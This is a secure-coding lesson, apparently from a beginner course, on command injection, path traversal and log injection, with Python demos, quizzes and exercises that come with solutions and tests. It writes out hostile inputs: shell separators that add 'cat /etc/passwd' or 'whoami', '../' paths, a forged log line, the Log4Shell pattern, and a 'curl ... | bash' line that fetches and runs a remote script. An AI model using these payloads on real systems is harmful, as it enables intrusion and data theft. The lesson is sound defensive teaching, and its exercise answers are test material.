---
title: Commands, Paths and Logs
---
The database is not the only interpreter on TundeMart's web server. Chidi's staff admin page has two more features that take text from a form: a **device check**, where staff type the address of a card terminal to see whether it answers, and an **invoice download**, where customers fetch a PDF by name. And every failed login is written to a log file, word for word.

Each feature hands outside text to something that reads it as instructions: the operating system's shell, the file system and the people (and programs) that read logs. In this lesson you will see the same injection mistake in each place and learn the matching fix. The rule from the last two lessons does not change: keep data out of the instructions.

## The shell is an interpreter too

When you type into a terminal, a program called the **shell** reads your line, splits it into words and runs commands. Some characters have special meanings to it. You met the pipe in Module 2:

```shell sim label="Analyst workstation"
grep "Failed password" evidence/auth.log | wc -l
```

The `|` is not passed to `grep`; the shell sees it and connects two commands. On a real Linux shell, `;` means "then run another command", `&&` means "if that worked, run another", and `$(...)` means "run this and paste in its output". (The lab terminal understands pipes, but not `;` or `&&`.)

Python's `shlex` module splits text the way a Unix shell does, so it can show you what a shell would see.

```python run
import shlex

for line in ["ping -c 1 10.10.0.50",
             "ping -c 1 10.10.0.50; cat /etc/passwd",
             "ping -c 1 10.10.0.50 && whoami"]:
    print(list(shlex.shlex(line, posix=True, punctuation_chars=True)))
```

`shlex.shlex(...)` produces the pieces one by one, and `punctuation_chars=True` keeps characters such as `;` and `&&` as pieces of their own, as a shell treats them. `list()` collects the pieces so they can be printed together.

## Chidi's device check

The device check runs the `ping` command (Module 3) with the address a member of staff typed. Chidi wrote it like this. `os.system()` hands one line of text to the shell and waits for it to finish.

```python
import os

def check_device(host):
    return os.system("ping -c 1 " + host)
```

You already know what is wrong: the visitor's text is glued into an instruction. Here is what a shell would make of it if someone typed an address with a little extra on the end.

```python run
import shlex

def commands(line):
    found, words = [], []
    for piece in shlex.shlex(line, posix=True, punctuation_chars=True):
        if piece in (";", "&&", "||", "|"):
            found.append(words)
            words = []
        else:
            words.append(piece)
    found.append(words)
    return found

host = "10.10.0.50; cat /etc/passwd"
line = "ping -c 1 " + host
print("The shell receives:", line)
for command in commands(line):
    print("It runs:", command)
```

The function collects words until it meets a separator, then starts a new command. The shell would run `ping`, then `cat /etc/passwd`, which prints the server's list of accounts to the attacker. This is **command injection**, and it is often the most serious kind, because the attacker can run any command the web server's account is allowed to run.

```shell sim label="Shop web server" host="web01"
id www-data
cat /tmp/.cache/update.sh
```

Web servers on Ubuntu run as the account `www-data`, so injected commands would run with its permissions. The second file is one you met in Module 2: the line `curl -s http://198.51.100.23/x.sh | bash` downloads a script from the internet and runs it straight away.

%% redteam What attackers run first
After a successful injection, attackers usually run `id` or `whoami` to see which account they have, then a line like the one in `update.sh` to download their own tools. A command injection flaw in Palo Alto Networks firewalls (CVE-2024-3400, CVSS 10.0) was exploited in April 2024 before a fix existed, and gave attackers root on the devices.
%% end

## The fix: no shell, a list of arguments

The fix has the same shape as placeholders: keep the instruction and the data apart. Python's `subprocess.run()` can start a program directly, without a shell, if you give it a **list**: the program's name, then each argument as a separate item.

```python
import subprocess

def check_device(host):
    return subprocess.run(["ping", "-c", "1", host], timeout=5)
```

No shell reads the text, so `;` and `&&` mean nothing: the whole address, extras and all, reaches `ping` as one argument. Ping looks for a machine with that strange name, fails to find one, and nothing else runs. (These programs cannot run in your browser, so the next example shows the list rather than running it.)

```python run
import shlex

host = "10.10.0.50; cat /etc/passwd"
cmd = ["ping", "-c", "1", host]
print(cmd)
print(len(cmd), "arguments; the last one is:", cmd[-1])
print("How a shell would need it written:", shlex.join(cmd))
```

`cmd[-1]` is the last item of a list. `shlex.join()` shows how you would have to type the list into a shell, with quotes keeping the address in one piece.

One gap remains. A value that starts with `-`, such as `-c 100000`, can still be read as an option by the program itself. Checking that the value has the expected shape closes the gap, and for an address Python's `ipaddress` module (Module 3) does the checking.

```python run
import ipaddress

def ping_command(host):
    try:
        ipaddress.ip_address(host)
    except ValueError:
        return None
    return ["ping", "-c", "1", host]

for host in ["10.10.0.50", "10.10.0.50; whoami", "-c 100000", "999.1.1.1"]:
    print(repr(host), "->", ping_command(host))
```

`ipaddress.ip_address()` accepts a real address and raises `ValueError` for anything else, so only real addresses reach the command.

%% question q-cmd-args | predict
What does this program print?

```python
host = "10.10.0.50 && whoami"
cmd = ["ping", "-c", "1", host]
print(len(cmd), cmd[3])
```
%% answer
4 10.10.0.50 && whoami
%% explain
The list has four items, and the whole of `host`, including `&& whoami`, is the fourth. Because `subprocess.run()` with a list starts `ping` directly, no shell ever sees the `&&`, so `whoami` is never run.
%% end

%% blueteam Prefer no command at all
Often no outside program is needed: Python can read files, copy them and check network connections by itself. When a command is needed, use a list without a shell, let staff pick from a menu rather than type, and run the web server under an account that can do as little as possible.
%% end

## Paths: `..` climbs out of the folder

The invoice download reads `/srv/invoices/` plus the name the customer asked for. In a path, `..` means "the folder above". A name such as `../../etc/passwd` climbs out of the invoices folder and into the rest of the system. This is **path traversal**.

```python run
import os

base = "/srv/invoices"
for name in ["INV-1042.pdf", "../../etc/passwd", "/etc/passwd", "2026/../INV-1042.pdf"]:
    full = os.path.normpath(os.path.join(base, name))
    print(f"{name:22} -> {full}")
```

`os.path.join()` joins path pieces with `/`, and `os.path.normpath()` works out the `..` steps to give the final path. Look at the third line: when a piece starts with `/`, `join()` throws away everything before it. Two different tricks, one result: the server would hand over the file below.

```shell sim label="Shop web server" host="web01"
cat /etc/passwd
```

The list of accounts helps an attacker choose usernames to guess, and the same trick can reach configuration files full of passwords, such as the `.env` file from Module 8.

The safe check works out the final path first and then asks whether it is still inside the folder. Comparing the start of the text is not enough, because `/srv/invoices-old` also starts with `/srv/invoices`.

```python run
import os

def safe_path(base, name):
    full = os.path.normpath(os.path.join(base, name))
    if full != base and os.path.commonpath([base, full]) == base:
        return full
    return None

base = "/srv/invoices"
for name in ["INV-1042.pdf", "../../etc/passwd", "/etc/passwd", "../invoices-old/INV-0001.pdf"]:
    print(f"{name:30} -> {safe_path(base, name)}")
```

`os.path.commonpath()` returns the longest folder path that two paths share. If that is the invoices folder itself, the file is inside it. On a real server, use `os.path.realpath()` instead of `normpath()`, because it also follows shortcuts (symbolic links) to where they really lead. Better still, do not accept file names at all: accept an invoice number, check that it is digits only, and build the name yourself.

Path checks that look for `../` in the text are fragile. Apache web server 2.4.49 had a path traversal flaw (CVE-2021-41773) that was already being exploited when it was announced in October 2021, and the first fix, in 2.4.50, missed an encoded form of the same trick and had to be fixed again in 2.4.51.

%% question q-cmd-join | predict
What does this program print?

```python
import os
print(os.path.join("/srv/invoices", "/etc/passwd"))
```
%% answer
/etc/passwd
%% explain
When a later piece starts with `/`, `os.path.join()` discards everything before it, so the invoices folder disappears. That is why a path check must look at the final, normalised path and not at the name the visitor sent.
%% end

## Logs: a username that writes its own line

Log files are read by people and by alerting programs, and they trust each line to be what it looks like. The attacker's choice of usernames is already in TundeMart's log:

```shell sim label="Analyst workstation"
grep "invalid user" evidence/auth.log
```

The attacker typed `admin`, `test` and `oracle`, and the server wrote them down. Now imagine a login form that writes failed attempts with an f-string, and a "username" that contains a newline character, written `\n` in Python.

```python run
def log_failed(username):
    print(f"2026-03-16 10:02:10 LOGIN FAILED user={username}")

def log_failed_safely(username):
    print(f"2026-03-16 10:02:10 LOGIN FAILED user={username!r}")

attack = "nobody\n2026-03-16 10:02:11 LOGIN OK user=tunde"
log_failed(attack)
print("---")
log_failed_safely(attack)
```

The first version writes a second line that looks like a real successful login for Tunde. This is **log injection**: the attacker forges evidence, hides their tracks or confuses whoever investigates. In the safe version, `!r` inside the f-string uses `repr()`, which shows the text in quotes with special characters written as codes such as `\n`, so one event always stays one line.

%% redteam When the logger itself is the interpreter
Log4Shell (CVE-2021-44228, CVSS 10.0, December 2021) was injection into a logging library. Log4j, used by thousands of Java programs, treated text such as `${jndi:ldap://...}` inside a logged message as an instruction to fetch and run code. Attackers put it in usernames, search boxes and browser names, anything that might be logged.
%% end

## One rule, many interpreters

| Interpreter | Dangerous characters | Safe approach |
| --- | --- | --- |
| Database (SQL) | `'` `--` `;` | placeholders; allowlists for names |
| Shell | `;` `&&` `\|` `$( )` | a list of arguments, no shell; validate the shape |
| File system | `..` `/` | build the name yourself, or check the final path |
| Log file | newline `\n` | `!r` or escape special characters |
| Browser (HTML) | `<` `>` `"` | output encoding (Module 10) |

## Your turn

%% exercise ex-cmd-device | Pick from a menu
Staff should choose a device from a menu instead of typing an address. Write `device_command(name)` that looks up `name` in `DEVICES` and returns the list `["ping", "-c", "1", address]`, or `None` if the name is not in the menu.
%% starter
DEVICES = {"till-1": "10.10.0.50", "dispatch-tablet": "10.10.0.14"}

def device_command(name):
    # Return ["ping", "-c", "1", address] for a known device, else None
    pass
%% solution
DEVICES = {"till-1": "10.10.0.50", "dispatch-tablet": "10.10.0.14"}

def device_command(name):
    if name not in DEVICES:
        return None
    return ["ping", "-c", "1", DEVICES[name]]
%% tests
expect(device_command("till-1"), ["ping", "-c", "1", "10.10.0.50"], "the till")
expect(device_command("dispatch-tablet"), ["ping", "-c", "1", "10.10.0.14"], "the tablet")
expect(device_command("till-1; whoami"), None, "extra text is not a menu choice")
expect(device_command("10.10.0.50"), None, "an address typed by hand is refused")
%% hint
`name not in DEVICES` is `True` when the name is not one of the dictionary's keys.
%% hint
For a known name, the address is `DEVICES[name]`; put it last in the list.
%% end

%% exercise ex-cmd-log | One event, one line
Write `log_line(time, username, outcome)` that returns a log line in this form, with the username written by `repr()` so special characters cannot start a new line:

```output
2026-03-16 10:02:10 LOGIN FAILED user='amara'
```
%% starter
def log_line(time, username, outcome):
    # Return "TIME LOGIN OUTCOME user=..." with the username shown by repr()
    pass
%% solution
def log_line(time, username, outcome):
    return f"{time} LOGIN {outcome} user={username!r}"
%% tests
expect(log_line("2026-03-16 10:02:10", "amara", "FAILED"), "2026-03-16 10:02:10 LOGIN FAILED user='amara'", "an ordinary name")
forged = log_line("2026-03-16 10:02:10", "nobody\n2026-03-16 10:02:11 LOGIN OK user=tunde", "FAILED")
check("\n" not in forged, "a newline in the username does not start a new line")
check(forged.endswith("user=tunde'"), "the whole username is still recorded")
expect(log_line("2026-03-16 10:03:00", "tunde", "OK"), "2026-03-16 10:03:00 LOGIN OK user='tunde'", "a success")
%% hint
Inside an f-string, `{username!r}` shows the value as `repr()` would: in quotes, with a newline written as `\n`.
%% hint
The whole line is `f"{time} LOGIN {outcome} user={username!r}"`.
%% end

%% exercise ex-cmd-audit | Challenge: review the code for shells
Write `risky_lines(code)` that takes Python source code as text and returns a list of the line numbers (counting from 1) of every line that calls `os.system(`, calls `os.popen(` or contains `shell=True`.
%% starter
def risky_lines(code):
    # Return the numbers of lines that hand text to a shell
    pass
%% solution
def risky_lines(code):
    found = []
    for number, line in enumerate(code.splitlines(), start=1):
        if "os.system(" in line or "os.popen(" in line or "shell=True" in line:
            found.append(number)
    return found
%% tests
SAMPLE = '''import os, subprocess

def check_device(host):
    return os.system("ping -c 1 " + host)

def disk_space():
    return subprocess.run(["df", "-h"], capture_output=True)

def make_thumbnail(name):
    subprocess.run("convert " + name + " thumb.jpg", shell=True)

def uptime():
    return os.popen("uptime").read()
'''
expect(risky_lines(SAMPLE), [4, 10, 13], "three risky lines")
expect(risky_lines("import subprocess\nsubprocess.run(['ls', '-l'])\n"), [], "a list with no shell is fine")
check(calls("enumerate") or calls("splitlines"), "goes through the code line by line")
%% hint
`enumerate(code.splitlines(), start=1)` gives each line with its number.
%% hint
Check the three warning signs with `in`, joined by `or`, and `.append()` the number when one is found.
%% end

## What you learned

- The **shell** reads special characters such as `;`, `&&`, `|` and `$( )`. Gluing outside text into a shell command (`os.system()`, `shell=True`) allows **command injection**, often the most damaging kind.
- Start programs with a **list of arguments** and no shell (`subprocess.run([...])`), check the value's shape (for example with `ipaddress`), and prefer a menu of allowed choices.
- **Path traversal** uses `..` (and absolute paths) to escape a folder. Build file names yourself, or normalise the final path and check it with `os.path.commonpath()`; `startswith()` is not enough.
- **Log injection** uses newlines to forge log lines; `!r` in an f-string keeps one event on one line. Log4Shell showed that a logger can be an interpreter too.
- Every interpreter needs the same rule: keep data out of the instructions, and use the safe interface each one provides.
